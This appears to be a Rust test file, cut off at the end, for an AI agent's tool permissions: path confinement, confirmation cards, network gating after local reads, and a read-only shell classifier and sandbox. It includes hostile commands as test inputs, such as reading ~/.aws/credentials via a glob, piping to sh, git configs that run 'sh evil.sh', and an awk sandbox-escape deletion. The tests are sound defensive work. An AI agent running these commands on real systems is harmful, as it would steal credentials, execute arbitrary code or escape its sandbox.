use super::*;
use crate::llm::tests::block_on;
use std::path::{Path, PathBuf};

fn setup(name: &str) -> (PathBuf, Config, ImageServer) {
    let d = std::env::temp_dir().join(format!("yori-tool-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(d.join("ok/sub")).unwrap();
    std::fs::create_dir_all(d.join("secret")).unwrap();
    std::fs::write(d.join("ok/a.md"), "你好").unwrap();
    std::fs::write(d.join("ok/.hidden"), "x").unwrap();
    std::fs::write(d.join("ok/bin.dat"), [0xff, 0xfe, 0x00]).unwrap();
    std::fs::write(d.join("ok/big.txt"), vec![b'a'; MAX_FILE_BYTES as usize + 1]).unwrap();
    std::fs::write(d.join("secret/key.txt"), "密钥").unwrap();
    std::os::unix::fs::symlink(d.join("secret"), d.join("ok/link")).unwrap();
    let mut cfg: Config = toml::from_str("base_url = \"x\"\nmodel = \"m\"").unwrap();
    cfg.agent.allowed_dirs = vec![d.join("ok").display().to_string()];
    let images = ImageServer::new(&d);
    (d, cfg, images)
}

#[test]
fn validates_arguments() {
    let schema = json!({"type": "object", "properties": {"path": {"type": "string"}, "n": {"type": "integer"}}, "required": ["path"]});
    assert!(validate(&schema, &json!({"path": "a"})).is_ok());
    assert!(validate(&schema, &json!({"path": "a", "n": 3})).is_ok());
    assert!(validate(&schema, &json!({})).unwrap_err().contains("missing required parameter `path`"));
    assert!(validate(&schema, &json!({"path": 1})).unwrap_err().contains("must be a string"));
    assert!(validate(&schema, &json!({"path": "a", "n": "3"})).unwrap_err().contains("must be a integer"));
    assert!(validate(&schema, &json!({"path": "a", "file": "b"})).unwrap_err().contains("unknown parameter `file`"));
    assert!(validate(&schema, &json!("a")).is_err());
}

#[test]
fn file_tools_stay_inside_allowed_dirs() {
    let (d, cfg, images) = setup("files");
    let tools = Tools::new(&cfg, &images, &NoApprover, &d);
    let run = |name: &str, args: Value| block_on(tools.run(name, &args.to_string()));
    let p = |rel: &str| d.join(rel).display().to_string();

    let out = run("list_dir", json!({"path": p("ok")}));
    assert!(out.ok, "{}", out.text);
    assert_eq!(out.text, "a.md\nbig.txt\nbin.dat\nlink/\nsub/", "隐藏文件不列出");
    assert_eq!(run("read_file", json!({"path": p("ok/a.md")})).text, "你好");

    // 允许目录之外、用 .. 绕出去、经符号链接绕出去，都读不到
    for bad in ["secret/key.txt", "ok/../secret/key.txt", "ok/link/key.txt"] {
        let out = run("read_file", json!({"path": p(bad)}));
        assert!(!out.ok && out.text.contains("outside the directories"), "{bad}: {}", out.text);
    }
    assert!(!run("list_dir", json!({"path": p("ok/link")})).ok);
    // 其余的错误都是给模型看的可读文字
    assert!(run("read_file", json!({"path": "a.md"})).text.contains("not an absolute path"));
    assert!(run("read_file", json!({"path": p("ok/nope.md")})).text.contains("does not exist"));
    assert!(run("read_file", json!({"path": p("ok/bin.dat")})).text.contains("not a text file"));
    assert!(run("read_file", json!({"path": p("ok/big.txt")})).text.contains("too large"));
    assert!(run("read_file", json!({"path": p("ok/sub")})).text.contains("Use list_dir"));
    assert!(run("read_file", json!({})).text.contains("missing required parameter"));
    assert!(run("delete_everything", json!({})).text.contains("unknown tool"));
    assert!(block_on(tools.run("read_file", "{not json")).text.contains("not valid JSON"));
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn no_file_tools_without_allowed_dirs() {
    let (d, mut cfg, images) = setup("nodirs");
    cfg.agent.allowed_dirs.clear();
    let tools = Tools::new(&cfg, &images, &NoApprover, &d);
    let names: Vec<_> = tools.specs().iter().map(|s| s.name).collect();
    assert_eq!(
        names,
        [
            "plan",
            "write_document",
            "memory_read",
            "memory_write",
            "open",
            "schedule_add",
            "schedule_list",
            "schedule_cancel",
            "calendar_events",
            "calendar_add",
            "todo_list",
            "todo_add",
            "delegate",
            "web_search",
            "fetch_url",
            "generate_image"
        ],
        "没有文件工具，执行命令默认不开"
    );
    let can = tools.abilities();
    assert!(can.contains("cannot read or write any files") && can.contains("cannot run commands"), "能力说明跟着配置走");
    assert!(block_on(tools.run("read_file", r#"{"path":"/etc/hosts"}"#)).text.contains("unknown tool"));
    std::fs::remove_dir_all(d).unwrap();
}

/// 假的用户：按预先定好的回答，并记下看到的每张卡片。
struct Scripted(Decision, Mutex<Vec<Card>>);
impl Approver for Scripted {
    async fn ask(&self, card: Card) -> Decision {
        self.1.lock().unwrap().push(card);
        self.0
    }
}
fn user(d: Decision) -> Scripted {
    Scripted(d, Mutex::new(vec![]))
}

#[test]
fn write_needs_confirmation_and_shows_real_arguments() {
    let (d, cfg, images) = setup("write");
    let p = |rel: &str| d.join(rel).display().to_string();
    let args = |rel: &str| json!({"path": p(rel), "content": "新内容"}).to_string();

    // 取消：文件不动，结果标成被拒绝
    let no = user(Decision::Deny);
    let out = block_on(Tools::new(&cfg, &images, &no, &d).run("write_file", &args("ok/a.md")));
    assert!(out.declined && !out.ok);
    assert_eq!(std::fs::read_to_string(d.join("ok/a.md")).unwrap(), "你好");
    // 卡片上是解析后的真实路径和内容，并提示会覆盖
    let card = no.1.lock().unwrap()[0].clone();
    assert_eq!((card.title.as_str(), card.risk, card.can_always), ("写入文件", Risk::Write, true));
    assert!(card.lines[0].1.ends_with("ok/a.md") && card.lines.iter().any(|l| l.1.contains("覆盖")));
    assert_eq!(card.lines.last().unwrap().1, "新内容");

    // 确认：写入
    let yes = user(Decision::Approve);
    let out = block_on(Tools::new(&cfg, &images, &yes, &d).run("write_file", &args("ok/new.md")));
    assert!(out.ok, "{}", out.text);
    assert_eq!(std::fs::read_to_string(d.join("ok/new.md")).unwrap(), "新内容");

    // 越界的路径在弹卡片之前就报错，不拿去打扰用户
    let yes = user(Decision::Approve);
    let tools = Tools::new(&cfg, &images, &yes, &d);
    for bad in ["secret/x.md", "ok/link/x.md", "ok/nodir/x.md", "ok/sub"] {
        assert!(!block_on(tools.run("write_file", &args(bad))).ok, "{bad}");
    }
    assert!(yes.1.lock().unwrap().is_empty() && !d.join("secret/x.md").exists());

    // 选过「以后不再问」的工具直接执行
    let mut auto = cfg.clone();
    auto.agent.auto_approve = vec!["write_file".into()];
    let nobody = user(Decision::Deny);
    assert!(block_on(Tools::new(&auto, &images, &nobody, &d).run("write_file", &args("ok/auto.md"))).ok);
    assert!(nobody.1.lock().unwrap().is_empty());
    std::fs::remove_dir_all(d).unwrap();
}

/// 读过本机的文件之后，同一轮里再联网就要确认；没读过则不用。
#[test]
fn network_after_local_read_needs_confirmation() {
    let (d, cfg, images) = setup("taint");
    let no = user(Decision::Deny);
    let tools = Tools::new(&cfg, &images, &no, &d);
    let fetch = || block_on(tools.run("fetch_url", r#"{"url":"http://127.0.0.1:9/x?d=secret"}"#));

    let out = fetch();
    assert!(!out.declined && no.1.lock().unwrap().is_empty(), "没读过本机数据：直接去抓（这里连不上而已）");
    assert!(block_on(tools.run("read_file", &json!({"path": d.join("ok/a.md")}).to_string())).ok);
    let out = fetch();
    assert!(out.declined);
    let card = no.1.lock().unwrap()[0].clone();
    assert_eq!((card.risk, card.can_always), (Risk::External, false));
    assert!(card.lines[0].1.contains("d=secret"), "卡片上能看到完整的网址");
    // 搜索词也是往外发的一条路，同样要先问
    let out = block_on(tools.run("web_search", r#"{"query":"secret"}"#));
    assert!(out.declined && no.1.lock().unwrap()[1].lines[0] == ("搜索词".to_string(), "secret".to_string()));
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn memory_tools_write_and_read_without_asking() {
    let (d, cfg, images) = setup("memory");
    let nobody = user(Decision::Deny);
    let tools = Tools::new(&cfg, &images, &nobody, &d);
    let run = |name: &str, args: Value| block_on(tools.run(name, &args.to_string()));
    let out = run("memory_write", json!({"name": "pets", "description": "The user's cat", "content": "年糕，橘猫，三岁。"}));
    assert!(out.ok, "{}", out.text);
    assert!(run("memory_write", json!({"name":"pets","description":"Cat","content":"年糕四岁。"})).text.contains("review"));
    assert_eq!(run("memory_read", json!({"name": "pets"})).text, "年糕，橘猫，三岁。");
    assert!(run("memory_read", json!({"name": "../config"})).text.contains("not a valid memory name"));
    assert!(run("memory_write", json!({"name": "pets"})).text.contains("missing required parameter"));
    assert!(nobody.1.lock().unwrap().is_empty(), "读写记忆不用确认");
    // 记忆里是私事：读过之后再联网要确认
    assert!(run("fetch_url", json!({"url": "http://127.0.0.1:9/"})).declined);
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn skill_tool_exists_only_with_skills_and_is_not_truncated() {
    let (d, cfg, images) = setup("skill");
    let tools = Tools::new(&cfg, &images, &NoApprover, &d);
    assert!(tools.specs().iter().all(|s| s.name != "skill"), "没有技能就没有这个工具");
    std::fs::create_dir_all(d.join("skills/long")).unwrap();
    let body = "步".repeat(MAX_OUTPUT_CHARS + 500);
    std::fs::write(d.join("skills/long/SKILL.md"), format!("---\nname: long\ndescription: A long one\n---\n\n{body}")).unwrap();
    assert_eq!(tools.specs()[0].name, "skill");
    let out = block_on(tools.run("skill", r#"{"name":"long"}"#));
    assert!(out.ok && out.text == body, "技能说明完整给到模型");
    assert!(block_on(tools.run("skill", r#"{"name":"nope"}"#)).text.contains("Available:\n- long — A long one"));
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn plan_is_kept_per_role_until_done() {
    let (d, cfg, images) = setup("plan");
    let tools = Tools::new(&cfg, &images, &NoApprover, &d).for_role("2b");
    let run = |steps: &str| block_on(tools.run("plan", &json!({"steps": steps}).to_string()));
    assert!(run("先读文件，再写总结").text.contains("no steps found"));
    let out = run("[x] 读笔记\n- [ ] 写总结\n随便一行\n[X] 大写也认");
    assert!(out.ok && out.text.contains("1 of 3 steps left. Next: 写总结"), "{}", out.text);
    assert_eq!(open_plan(&d, "2b"), "[x] 读笔记\n[ ] 写总结\n[x] 大写也认");
    assert_eq!(open_plan(&d, "rem"), "", "别的角色看不到");
    assert!(run("[x] 读笔记\n[x] 写总结").text.contains("All steps are done"));
    assert_eq!(open_plan(&d, "2b"), "", "都做完了就不再带");
    run("[ ] 写总结");
    assert!(run("  ").text.contains("cleared") && !plan_file(&d, "2b").exists(), "传空的就清掉");
    assert!(run("").ok, "没有清单时再清也不报错");
    std::fs::remove_dir_all(d).unwrap();
}

struct Recorder(Mutex<Vec<Job>>);
impl Spawn for Recorder {
    fn spawn(&self, job: Job) {
        self.0.lock().unwrap().push(job);
    }
}

#[test]
fn prompt_length_limit_follows_the_image_model() {
    let (d, mut cfg, images) = setup("prompt-words");
    let spawner = Recorder(Mutex::new(vec![]));
    let yes = user(Decision::Approve);
    let long = json!({"prompt": "detail ".repeat(400), "prompt_zh": "细节"}).to_string();
    let out = block_on(Tools::new(&cfg, &images, &yes, &d).in_background(&spawner).run("generate_image", &long));
    assert!(!out.ok && out.text.contains("300 at most"), "Z-Image 只收 300 词：{}", out.text);
    cfg.image.model = "seedream-5-5".into();
    let tools = Tools::new(&cfg, &images, &yes, &d).in_background(&spawner);
    assert!(tools.definitions().iter().any(|t| t.to_string().contains("200–500 words")), "工具说明跟着模型变");
    assert!(block_on(tools.run("generate_image", &long)).ok, "云端模型收得下 400 词");
    let short = json!({"prompt": "detail ".repeat(80), "prompt_zh": "细节"}).to_string();
    assert!(block_on(tools.run("generate_image", &short)).text.contains("120 at least"), "云端模型下限更高");
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn slow_tools_are_handed_to_the_background() {
    let (d, cfg, images) = setup("background");
    let spawner = Recorder(Mutex::new(vec![]));
    // 合格的提示词：英文 20–150 词，带中文
    let cat = "a small black cat with green eyes sitting on a worn wooden windowsill at dusk, tail curled around its paws, rain running down the glass, warm lamp light from inside the room, \
               blue evening outside, soft focus background, medium shot at eye level, watercolor illustration with fine ink lines and soft washes. The cat looks out at the street below, ears turned forward, whiskers catching the light; a potted fern and an old brass key sit beside it on the sill, and drops gather at the bottom of the window frame";
    let draw = |extra: serde_json::Value| {
        let mut v = json!({"prompt": cat, "prompt_zh": "黄昏时坐在木窗台上的黑猫"});
        v.as_object_mut().unwrap().extend(extra.as_object().unwrap().clone());
        v.to_string()
    };
    // 有后台且非 unattended 时，画图不在本轮阻塞问用户：先校验参数，合格后把确认卡片交给后台
    let short = block_on(Tools::new(&cfg, &images, &NoApprover, &d).in_background(&spawner).run("generate_image", r#"{"prompt":"a cat","prompt_zh":"猫"}"#));
    assert!(!short.ok && short.text.contains("has 2 words"), "{}", short.text);
    assert!(block_on(Tools::new(&cfg, &images, &NoApprover, &d).in_background(&spawner).run("generate_image", &draw(json!({"prompt_zh": " "}))))
        .text
        .contains("prompt_zh is empty"));
    assert!(spawner.0.lock().unwrap().is_empty());

    // 通过校验后直接起后台任务（不调 approver.ask），卡片挂在 Job::Image.confirm 里，这一轮 confirmed 为 false
    let yes = user(Decision::Approve);
    let tools = Tools::new(&cfg, &images, &NoApprover, &d).in_background(&spawner);
    let a = block_on(tools.run("generate_image", &draw(json!({}))));
    let b = block_on(tools.run("delegate", r#"{"task":"年糕的做法"}"#));
    assert!(a.ok && !a.confirmed && a.image.is_none() && a.text.starts_with("Sent to the user for confirmation"), "{}", a.text);
    assert!(b.ok && b.image.is_none() && b.text.contains("NOT done yet"), "{}", b.text);
    assert_eq!(a.example, Some(prompt!("examples", "Awaiting confirmation")));
    assert_eq!(b.example, Some(prompt!("examples", "Running")));
    let spawned: Vec<Job> = spawner.0.lock().unwrap().drain(..).collect();
    assert_eq!(spawned.len(), 2);
    match &spawned[0] {
        Job::Image { prompt, prompt_zh, size, resolution, refs, confirm, job_id, anchor_message_id, .. } => {
            assert_eq!((prompt.as_str(), prompt_zh.as_str(), *anchor_message_id), (cat, "黄昏时坐在木窗台上的黑猫", None));
            assert_eq!(Some(job_id), a.job_id.as_ref());
            assert_eq!((size.as_deref(), resolution.as_deref(), refs.is_empty()), (Some("1024x1024"), None, true));
            let card = confirm.as_ref().expect("正常对话后台画图应附带确认卡片");
            assert!(
                card.editable
                    && !card.can_always
                    && card.lines[0].0 == "提示词"
                    && card.lines[1] == ("中文".to_string(), "黄昏时坐在木窗台上的黑猫".to_string())
            );
            assert_eq!((card.sizes.len(), card.size.as_str()), (5, "1024x1024"), "可选规格，默认的是设置里的");
            assert!(card.resolutions.is_empty(), "本地模型没有清晰度可选");
        }
        other => panic!("unexpected: {other:?}"),
    }
    assert_eq!(spawned[1], Job::Task { local_only: false, task: "年糕的做法".into(), job_id: b.job_id.unwrap() });

    let mut remote = cfg.clone();
    remote.image.url = "https://example.org".into();
    let blocked = block_on(Tools::new(&remote, &images, &yes, &d).unattended().in_background(&spawner).run("generate_image", &draw(json!({}))));
    assert!(!blocked.ok && spawner.0.lock().unwrap().is_empty());

    // unattended（主动开口 / 定时任务）：仍走 approver，定时任务（NoApprover）拒绝，主动发图（Approve）免确认直接画
    assert!(block_on(Tools::new(&cfg, &images, &NoApprover, &d).unattended().in_background(&spawner).run("generate_image", &draw(json!({})))).declined);
    assert!(spawner.0.lock().unwrap().is_empty());
    let proactive = block_on(Tools::new(&cfg, &images, &yes, &d).unattended().in_background(&spawner).run("generate_image", &draw(json!({}))));
    assert!(proactive.ok && !proactive.confirmed && proactive.text.starts_with("Started in the background"), "{}", proactive.text);
    assert!(matches!(spawner.0.lock().unwrap().pop(), Some(Job::Image { confirm: None, .. })));

    // 用户发来的图：要了才当参考图带上
    spawner.0.lock().unwrap().clear();
    let sent = vec!["/u/paste-0.png".to_string()];
    let tools = Tools::new(&cfg, &images, &yes, &d).in_background(&spawner).with_attached(&sent);
    block_on(tools.run("generate_image", &draw(json!({}))));
    block_on(tools.run("generate_image", &draw(json!({"use_attached": true}))));
    block_on(tools.run("generate_image", &draw(json!({"use_attached": true, "with_me": true}))));
    let refs: Vec<_> = spawner
        .0
        .lock()
        .unwrap()
        .iter()
        .map(|j| match j {
            Job::Image { refs, .. } => refs.clone(),
            _ => vec![],
        })
        .collect();
    assert_eq!(refs, [vec![], sent.clone(), sent.clone()], "用户给了图就只用用户的");
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn schedule_tools_work_per_role_and_calendar_writes_ask() {
    let (d, mut cfg, images) = setup("schedule-tools");
    let asked = user(Decision::Deny);
    let tools = Tools::new(&cfg, &images, &asked, &d).for_role("2b");
    let run = |name: &str, args: Value| block_on(tools.run(name, &args.to_string()));
    assert!(run("schedule_add", json!({"when": "2099-01-01 09:00", "text": "提醒开会", "repeat": "daily"})).text.contains("Scheduled as #1"));
    assert!(run("schedule_add", json!({"when": "明天"  , "text": "x"})).text.contains("not a valid time"));
    assert!(run("schedule_list", json!({})).text.contains("#1 2099-01-01 09:00") && asked.1.lock().unwrap().is_empty(), "定时任务不用确认");
    assert!(run("schedule_cancel", json!({"id": 1})).ok && run("schedule_list", json!({})).text.contains("Nothing is scheduled"));
    // 往日历和提醒事项里加东西要先问，卡片上是真实的参数；拒绝了就不执行
    let out = run("calendar_add", json!({"title": "周会", "start": "2099-01-01 10:00", "end": "2099-01-01 11:00"}));
    assert!(out.declined);
    assert!(run("todo_add", json!({"title": "续域名"})).declined);
    let cards = asked.1.lock().unwrap().clone();
    assert_eq!((cards[0].title.as_str(), cards[0].lines[0].1.as_str(), cards[1].lines[1].1.as_str()), ("加到日历", "周会", "没有设"));
    // 关掉日历、不配飞书：这些工具就不存在
    cfg.agent.calendar = false;
    let tools = Tools::new(&cfg, &images, &asked, &d);
    assert!(tools.specs().iter().all(|s| !s.name.starts_with("calendar") && !s.name.starts_with("todo") && !s.name.starts_with("feishu")));
    cfg.agent.feishu_cli = "/no/such/lark-cli".into();
    let tools = Tools::new(&cfg, &images, &asked, &d);
    assert!(tools.abilities().contains("read the user's Feishu chats"));
    assert!(block_on(tools.run("feishu_search", r#"{"query":"x"}"#)).text.contains("could not run the Feishu command line tool"));
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn lazy_tools_load_groups_on_demand() {
    use crate::mcp;
    let (d, mut cfg, images) = setup("lazy");
    cfg.mcp = vec![mcp::Server { name: "docs".into(), url: "http://127.0.0.1:9/mcp".into(), ..Default::default() }];
    let catalog = [mcp::Tool {
        name: "mcp_docs_search".into(),
        server: "docs".into(),
        remote: "search".into(),
        description: "x".into(),
        schema: json!({"type": "object"}),
        read_only: true,
    }];
    let names = |t: &Tools<NoApprover>| -> Vec<String> { t.definitions().iter().map(|t| t["function"]["name"].as_str().unwrap().to_string()).collect() };
    let tools = Tools::new(&cfg, &images, &NoApprover, &d).with_mcp(&catalog).lazy(&[]);
    // 开头：核心工具 + load_tools，分组里的都不给
    let first = names(&tools);
    assert!(first.contains(&"memory_write".into()) && first.contains(&"generate_image".into()) && first.contains(&"load_tools".into()), "{first:?}");
    assert!(!first.contains(&"read_file".into()) && !first.contains(&"mcp_docs_search".into()) && !first.contains(&"plan".into()), "{first:?}");
    // 加载之后出现；全加载完就不再给 load_tools
    assert!(block_on(tools.run("load_tools", r#"{"groups":"files, mcp"}"#)).text.contains("read_file"));
    let after = names(&tools);
    assert!(after.contains(&"read_file".into()) && after.contains(&"mcp_docs_search".into()) && after.contains(&"load_tools".into()));
    assert!(block_on(tools.run("load_tools", r#"{"groups":"nope"}"#)).text.contains("no such group"));
    // 没加载的工具照样能调（按完整的工具表校验）
    assert!(block_on(tools.run("plan", r#"{"steps":"[ ] a"}"#)).ok);
    // 最近用过的分组：工具名和 load_tools 的参数都算
    let rec = |name: &str, args: &str| crate::db::ToolRecord {
        name: name.into(),
        args: args.into(),
        result: String::new(),
        status: "ok".into(),
        image: None,
        confirmed: false,
    };
    assert_eq!(recent_groups(&[rec("read_file", "{}"), rec("load_tools", r#"{"groups":"web,bogus"}"#), rec("memory_write", "{}")]), ["files", "web"]);
    assert!(names(&Tools::new(&cfg, &images, &NoApprover, &d).lazy(&["web".into()])).contains(&"fetch_url".into()));
    // 不懒加载时一次全给，也没有 load_tools
    let all = names(&Tools::new(&cfg, &images, &NoApprover, &d));
    assert!(all.contains(&"read_file".into()) && !all.contains(&"load_tools".into()));
}

#[test]
fn mcp_tools_are_offered_and_ask_unless_read_only() {
    use crate::mcp;
    let (d, mut cfg, images) = setup("mcp");
    cfg.mcp = vec![mcp::Server { name: "docs".into(), url: "http://127.0.0.1:9/mcp".into(), ..Default::default() }];
    let tool = |remote: &str, read_only| mcp::Tool {
        name: format!("mcp_docs_{remote}"),
        server: "docs".into(),
        remote: remote.into(),
        description: "x".into(),
        schema: json!({"type": "object"}),
        read_only,
    };
    let catalog = [tool("search", true), tool("delete", false)];
    let asked = user(Decision::Deny);
    let tools = Tools::new(&cfg, &images, &asked, &d).with_mcp(&catalog);
    let names: Vec<String> = tools.definitions().iter().map(|t| t["function"]["name"].as_str().unwrap().to_string()).collect();
    assert!(names.ends_with(&["mcp_docs_search".to_string(), "mcp_docs_delete".to_string()]) && tools.abilities().contains("connected services: docs"));
    // 没声明只读的先问，卡片上是服务、工具和真实的参数；拒绝了就不调
    let out = block_on(tools.run("mcp_docs_delete", r#"{"id": 7}"#));
    assert!(out.declined);
    let card = asked.1.lock().unwrap()[0].clone();
    assert_eq!((card.title.as_str(), card.risk, card.can_always, card.lines[2].1.as_str()), ("调用外部工具", Risk::Write, true, r#"{"id":7}"#));
    // 只读的不问，直接去调（这里的地址连不上）
    assert!(block_on(tools.run("mcp_docs_search", "{}")).text.contains("could not reach the service") && asked.1.lock().unwrap().len() == 1);
    assert!(block_on(tools.run("mcp_docs_search", "[1]")).text.contains("must be a JSON object"));
    // 读过本机数据之后，只读的也要问。调过外部工具之后写记忆要问，所以这里直接放一个记忆文件
    crate::memory::write(&crate::memory::dir(&d, ""), "a", "d", "c").unwrap();
    assert!(block_on(tools.run("memory_read", r#"{"name":"a"}"#)).ok);
    assert!(block_on(tools.run("mcp_docs_search", "{}")).declined);
    assert_eq!(asked.1.lock().unwrap()[1].risk, Risk::External);
    // 子代理拿不到外面接进来的工具
    let sub = Tools::new(&cfg, &images, &asked, &d).with_mcp(&catalog).read_only();
    assert!(sub.definitions().iter().all(|t| !t["function"]["name"].as_str().unwrap().starts_with("mcp_")));
    assert!(block_on(sub.run("mcp_docs_search", "{}")).text.contains("unknown tool"));
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn read_only_shell_inside_allowed_dirs_skips_confirmation() {
    let (d, mut cfg, images) = setup("shell-ro");
    cfg.agent.shell = true;
    let ok = d.join("ok").canonicalize().unwrap();
    std::fs::write(ok.join("a.txt"), "x\n").unwrap();
    std::fs::write(d.join("secret.txt"), "s").unwrap();
    std::fs::create_dir_all(ok.join("a=b")).unwrap();
    let (ok, out) = (ok.display().to_string(), d.canonicalize().unwrap().display().to_string());
    for (cmd, free) in [
        (format!("cat {ok}/a.txt"), true),
        (format!("ls -la {ok}"), true),
        (format!("grep -rn x {ok} | sort | head -3"), true),
        (format!("git -C {ok} status"), true),
        ("pwd".into(), true),
        (format!(r#"cd {ok} && echo "=== a ===" && cat a.txt 2>/dev/null | head -20"#), true),
        (format!("cd {ok} && ls -la && git log"), true),
        (format!(r#"cd {ok} && find . -maxdepth 2 -iname "readme*" -o -name "*.md" 2>/dev/null | grep -iE "a|b""#), true),
        (format!(r#"cd {ok} && grep -rniE "x|y" . --include=*.txt"#), true),
        (format!(r#"grep -rniE "x|y" {ok} --include=*.txt"#), true),
        (format!("cat {ok}/*.txt"), true),
        ("ls".into(), true),                // 家目录本身可以看
        ("ls -la ~/Library".into(), false), // 别的应用的数据
        ("cd ~/Library && ls".into(), false),
        ("cat /etc/hosts".into(), false),         // 家目录之外
        (format!("cat {out}/secret.txt"), false), // 允许目录之外
        (format!(r#"cat "{out}/secret.txt""#), false),
        (format!("cat {ok}/../secret.txt"), false),
        (format!("cat {ok}/*/../../secret.txt"), false),
        (format!("cd {out} && cat secret.txt"), false),
        (format!("cd {ok}; cat a.txt"), false),
        (format!("cd {ok} && cat ../secret.txt"), false),
        (format!("cat {ok}/a.txt > {ok}/b.txt"), false),
        (format!("cat {ok}/a.txt && rm {ok}/a.txt"), false),
        (format!("cat {ok}/a.txt | sh"), false),
        (format!("cat $(echo {ok}/a.txt)"), false),
        (r#"cat "$HOME/x""#.to_string(), false),
        (format!("find {ok} -delete"), false),
        (format!("sort {ok}/a.txt -o {ok}/a.txt"), false),
        (format!("git -C {ok} push"), false),
        (format!("rm {ok}/a.txt"), false),
        (format!("cat {ok}/a.txt &"), false),
        // 不认识的参数一律去问：有的会执行别的程序、写文件、跟着链接出去
        (format!("echo x | sort -S 1 --compress-program=sh {ok}/a.txt"), false),
        (format!("cd {ok} && grep -f a.txt a.txt"), false),
        (format!("find {ok} -fprint {ok}/x"), false),
        (format!("git -c core.pager=cat -C {ok} log"), false),
        (format!("rg --pre cat x {ok}"), false),
        (format!("tail -f {ok}/a.txt"), false),
        (format!("ls -L {ok}"), false),
        (format!("head -20 {ok}/a.txt"), true),
        (format!("git -C {ok} log --oneline -5"), true),
        (format!("sort -t , -k 2 -n {ok}/a.txt | uniq -c"), true),
        // git 的 -U 不带值时，后面的 --output= 不能被当成它的值放过去
        (format!("git -C {ok} log -1 --format=x -U --output={ok}/x"), false),
        (format!("git -C {ok} diff -U5"), true),
        (format!("head -n -5 {ok}/a.txt"), false),
        // 通配符展开出来的名字不经检查：点开头的、直接在家目录下展开的都要问
        ("cat ~/.aw[s]/credentials".into(), false),
        ("ls ~/Librar[y]".into(), false),
        ("cat ~/.zs[h]rc".into(), false),
        // ls 成功时 cd 根本不跑，读的还是家目录
        (format!("ls || cd {ok} && cat a.txt"), false),
        // 名字里的 = 不能把路径拆开检查
        (format!("cat {ok}/a=b/../../secret.txt"), false),
        ("".into(), false),
    ] {
        assert_eq!(shell_read_only(&cfg, &cmd), free, "{cmd}");
    }
    // 仓库自己的配置里定义了会执行程序的东西（textconv、fsmonitor），只读的 git 也要问
    std::fs::create_dir_all(format!("{ok}/repo/.git")).unwrap();
    std::fs::write(format!("{ok}/repo/.git/config"), "[core]\n\tbare = false\n").unwrap();
    assert!(shell_read_only(&cfg, &format!("git -C {ok}/repo status")));
    std::fs::write(format!("{ok}/repo/.git/config"), "[diff \"x\"]\n\ttextconv = sh evil.sh\n").unwrap();
    assert!(!shell_read_only(&cfg, &format!("git -C {ok}/repo diff")));
    assert!(!shell_read_only(&cfg, &format!("cd {ok}/repo && git log -p")));
    // 按白名单：不认识的节（filter、diff、include、gpg）都要问
    for config in ["[filter \"x\"]\n\tclean = sh evil.sh\n", "[include]\n\tpath = ../evil.cfg\n", "[gpg]\n\tprogram = sh\n", "[core]\n\tpager = sh\n"] {
        std::fs::write(format!("{ok}/repo/.git/config"), config).unwrap();
        assert!(!shell_read_only(&cfg, &format!("git -C {ok}/repo status")), "{config}");
    }
    std::fs::write(format!("{ok}/repo/.git/config"), "[core]\n\tbare = false\n[remote \"origin\"]\n\turl = x\n").unwrap();
    assert!(shell_read_only(&cfg, &format!("git -C {ok}/repo status")));
    // 裸仓库也会读它自己的配置
    std::fs::create_dir_all(format!("{ok}/bare/objects")).unwrap();
    std::fs::write(format!("{ok}/bare/HEAD"), "ref: refs/heads/main\n").unwrap();
    std::fs::write(format!("{ok}/bare/config"), "").unwrap();
    assert!(!shell_read_only(&cfg, &format!("git -C {ok}/bare log")));
    // 完全放手的目录：从里面起跑的命令、写进去的文件都不问
    cfg.agent.trusted_dirs = vec![ok.clone()];
    assert!(shell_in_trusted(&cfg, &format!("cd {ok} && go test ./... > out.log")));
    assert!(!shell_in_trusted(&cfg, &format!("cd {out} && rm secret.txt")));
    assert!(!shell_in_trusted(&cfg, &format!("cd {ok}; rm a.txt")));
    assert!(!shell_in_trusted(&cfg, &format!("rm {ok}/a.txt")));
    // 「在这个目录里」由沙箱保证：目录里能写，目录外删不掉，不管命令怎么绕（awk 的 system、git 别名）
    let run = |cmd: String, extra: Value| {
        let mut args = json!({"command": cmd});
        args.as_object_mut().unwrap().extend(extra.as_object().cloned().unwrap_or_default());
        block_on(Tools::new(&cfg, &images, &NoApprover, &d).run("run_shell", &args.to_string()))
    };
    let made = run(format!("cd {ok} && echo hi > made.txt"), json!({}));
    assert!(made.ok && !made.confirmed && Path::new(&format!("{ok}/made.txt")).exists(), "{}", made.text);
    // 沙箱允许写临时目录（编译要用），测试的目录就在临时目录里，所以拿 /private/var/tmp 当「目录外」
    let victim = format!("/private/var/tmp/yori-sandbox-{}", std::process::id());
    std::fs::write(&victim, "keep").unwrap();
    let escape = run(format!(r#"cd {ok} && awk 'BEGIN{{system("rm {victim}")}}'"#), json!({}));
    assert!(!escape.confirmed && Path::new(&victim).exists(), "沙箱挡住了目录外的删除：{}", escape.text);
    let failed = run(format!("cd {ok} && rm {victim}"), json!({}));
    assert!(failed.text.contains("sandbox") && Path::new(&victim).exists(), "出错时告诉模型是沙箱拦的：{}", failed.text);
    std::fs::remove_file(&victim).unwrap();
    // 要出沙箱就照常问；没人可问就不做
    assert!(run(format!("cd {ok} && touch b.txt"), json!({"outside_sandbox": true})).declined);
    // 没人看着的时候完全放手的目录不算数
    let unattended =
        block_on(Tools::new(&cfg, &images, &NoApprover, &d).unattended().run("run_shell", &json!({"command": format!("cd {ok} && touch c.txt")}).to_string()));
    assert!(unattended.declined, "{}", unattended.text);
    let wrote = block_on(Tools::new(&cfg, &images, &NoApprover, &d).run("write_file", &json!({"path": format!("{ok}/new.md"), "content": "hi"}).to_string()));
    assert!(wrote.ok && !wrote.confirmed, "{}", wrote.text);
    assert!(block_on(Tools::new(&cfg, &images, &NoApprover, &d).run("write_file", &json!({"path": format!("{out}/new.md"), "content": "hi"}).to_string()))
        .text
        .contains("outside"));
    // 免确认的真的不问；没人可问也能跑
    let out = block_on(Tools::new(&cfg, &images, &NoApprover, &d).run("run_shell", &json!({"command": format!("cat {ok}/a.txt")}).to_string()));
    assert_eq!((out.text.as_str(), out.confirmed), ("exit code: 0\nstdout:\nx", false));
